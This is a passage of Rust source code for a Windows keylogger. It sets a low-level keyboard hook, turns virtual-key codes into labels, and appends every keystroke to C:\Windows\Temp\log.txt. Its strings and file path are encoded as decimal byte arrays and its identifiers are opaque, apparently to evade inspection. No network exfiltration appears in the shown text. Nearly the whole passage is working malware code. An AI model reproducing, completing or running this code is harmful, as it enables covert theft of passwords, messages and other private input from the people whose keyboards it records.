                0x79 => b2(&[91, 70, 49, 48, 93]), 0x7A => b2(&[91, 70, 49, 49, 93]), 0x7B => b2(&[91, 70, 49, 50, 93]),
                0x7C => b2(&[91, 70, 49, 51, 93]), 0x7D => b2(&[91, 70, 49, 52, 93]), 0x7E => b2(&[91, 70, 49, 53, 93]),
                0x7F => b2(&[91, 70, 49, 54, 93]), 0x80 => b2(&[91, 70, 49, 55, 93]), 0x81 => b2(&[91, 70, 49, 56, 93]),
                0x82 => b2(&[91, 70, 49, 57, 93]), 0x83 => b2(&[91, 70, 50, 48, 93]), 0x84 => b2(&[91, 70, 50, 49, 93]),
                0x85 => b2(&[91, 70, 50, 50, 93]), 0x86 => b2(&[91, 70, 50, 51, 93]), 0x87 => b2(&[91, 70, 50, 52, 93]),
                VK_NUMLOCK => b2(&[91, 78, 85, 77, 45, 76, 79, 67, 75, 93]), VK_SCROLL => b2(&[91, 83, 67, 82, 79, 76, 76, 45, 76, 79, 67, 75, 93]),
                VK_BACK => b2(&[91, 66, 65, 67, 75, 93]), VK_TAB => b2(&[91, 84, 65, 66, 93]), VK_CLEAR => b2(&[91, 67, 76, 69, 65, 82, 93]),
                VK_RETURN => b2(&[91, 69, 78, 84, 69, 82, 93]), VK_SHIFT => b2(&[91, 83, 72, 73, 70, 84, 93]),
                VK_CONTROL => b2(&[91, 67, 84, 82, 76, 93]), VK_MENU => b2(&[91, 65, 76, 84, 93]), VK_PAUSE => b2(&[91, 80, 65, 85, 83, 69, 93]),
                VK_CAPITAL => b2(&[91, 67, 65, 80, 45, 76, 79, 67, 75, 93]), VK_ESCAPE => b2(&[91, 69, 83, 67, 93]),
                VK_SPACE => b2(&[91, 83, 80, 65, 67, 69, 93]), VK_PRIOR => b2(&[91, 80, 65, 71, 69, 85, 80, 93]),
                VK_NEXT => b2(&[91, 80, 65, 71, 69, 68, 79, 87, 78, 93]), VK_END => b2(&[91, 69, 78, 68, 93]),
                VK_HOME => b2(&[91, 72, 79, 77, 69, 93]), VK_LEFT => b2(&[91, 76, 69, 70, 84, 93]),
                VK_UP => b2(&[91, 85, 80, 93]), VK_RIGHT => b2(&[91, 82, 73, 71, 72, 84, 93]),
                VK_DOWN => b2(&[91, 68, 79, 87, 78, 93]), VK_SELECT => b2(&[91, 83, 69, 76, 69, 67, 84, 93]),
                VK_PRINT => b2(&[91, 80, 82, 73, 78, 84, 93]), VK_SNAPSHOT => b2(&[91, 80, 82, 84, 83, 67, 82, 78, 93]),
                VK_INSERT => b2(&[91, 73, 78, 83, 93]), VK_DELETE => b2(&[91, 68, 69, 76, 93]),
                VK_HELP => b2(&[91, 72, 69, 76, 80, 93]), 0x30 => if v1 { "!" } else { "1" }, 0x31 => if v1 { "@" } else { "2" },
                0x32 => if v1 { "#" } else { "3" }, 0x33 => if v1 { "$" } else { "4" }, 0x34 => if v1 { "%" } else { "5" },
                0x35 => if v1 { "^" } else { "6" }, 0x36 => if v1 { "&" } else { "7" }, 0x37 => if v1 { "*" } else { "8" },
                0x38 => if v1 { "(" } else { "9" }, 0x39 => if v1 { ")" } else { "0" }, VK_LWIN => b2(&[91, 87, 73, 78, 93]),
                VK_RWIN => b2(&[91, 87, 73, 78, 93]), VK_LSHIFT => b2(&[91, 83, 72, 73, 70, 84, 93]),
                VK_RSHIFT => b2(&[91, 83, 72, 73, 70, 84, 93]), VK_LCONTROL => b2(&[91, 67, 84, 82, 76, 93]),
                VK_RCONTROL => b2(&[91, 67, 84, 82, 76, 93]), VK_OEM_1 => if v1 { ":" } else { ";" },
                VK_OEM_PLUS => if v1 { "+" } else { "=" }, VK_OEM_COMMA => if v1 { "<" } else { "," },
                VK_OEM_MINUS => if v1 { "_" } else { "-" }, VK_OEM_PERIOD => if v1 { ">" } else { "." },
                VK_OEM_2 => if v1 { "?" } else { "/" }, VK_OEM_3 => if v1 { "~" } else { "`" },
                VK_OEM_4 => if v1 { "{" } else { "[" }, VK_OEM_5 => if v1 { "\\" } else { "|" },
                VK_OEM_6 => if v1 { "}" } else { "]" }, VK_OEM_7 => if v1 { "\"" } else { "'" },
                VK_PLAY => b2(&[91, 80, 76, 65, 89, 93]), VK_ZOOM => b2(&[91, 90, 79, 79, 77, 93]),
                VK_OEM_CLEAR => b2(&[91, 67, 76, 69, 65, 82, 93]), VK_CANCEL => b2(&[91, 67, 84, 82, 76, 45, 67, 93]),
                _ => b2(&[91, 85, 78, 75, 78, 79, 87, 78, 93]),
            };

            if k >= VK_LSHIFT as i32 && k <= VK_RSHIFT as i32 {
                v1 = true;
            } else if k == VK_SHIFT as i32 {
                v1 = true;
            }

            a1(key);
        }

        if w_param == WM_KEYUP as usize && (p.vkCode == VK_LSHIFT as u32 || p.vkCode == VK_RSHIFT as u32) {
            v1 = false;
        }
    }

    CallNextHookEx(v3, n_code, w_param, l_param)
}

fn a1(content: &str) {
    let p: Vec<u8> = vec![67, 58, 92, 87, 105, 110, 100, 111, 119, 115, 92, 84, 101, 109, 112, 92, 108, 111, 103, 46, 116, 120, 116];
    let path = p.iter().map(|&x| x as char).collect::<String>();
    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open(path) {
        let _ = writeln!(f, "{}", content);
    }
}

unsafe fn a2() {
    UnhookWindowsHookEx(v3);
}

fn b2(arr: &[u8]) -> &'static str {
    let s: String = arr.iter().map(|&x| x as char).collect();
    Box::leak(s.into_boxed_str())
}

fn main(){
    unsafe{
        let s_start: Vec<u8> = vec![42, 91, 42, 93, 32, 76, 111, 103, 103, 101, 114, 32, 115, 116, 97, 114, 116, 101, 100];
        println!("{}", s_start.iter().map(|&x| x as char).collect::<String>());

        let h_instance = GetModuleHandleW(null_mut());

        if h_instance.is_null() {
            let s_fail: Vec<u8> = vec![70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 103, 101, 116, 32, 109, 111, 100, 117, 108, 101, 32, 104, 97, 110, 100, 108, 101];
            println!("{}", s_fail.iter().map(|&x| x as char).collect::<String>());
            return;
        }

        v3 = SetWindowsHookExW(
            WH_KEYBOARD_LL,
            Some(a0),
            h_instance,
            0,
        );

        if v3.is_null() {
            let s_hook_fail: Vec<u8> = vec![70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 115, 101, 116, 32, 104, 111, 111, 107];
            println!("{}", s_hook_fail.iter().map(|&x| x as char).collect::<String>());
            return;
        }

        let s_capture: Vec<u8> = vec![42, 91, 42, 93, 32, 75, 101, 121, 67, 97, 112, 116, 117, 114, 101, 32, 115, 116, 97, 114, 116, 101, 100, 32, 104, 97, 110, 100, 108, 101, 114, 32, 115, 101, 116];
        println!("{}", s_capture.iter().map(|&x| x as char).collect::<String>());

        let mut msg: MSG = std::mem::zeroed();
        while GetMessageW(&mut msg, null_mut(), 0, 0) > 0{
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }

        a2();
    }
}
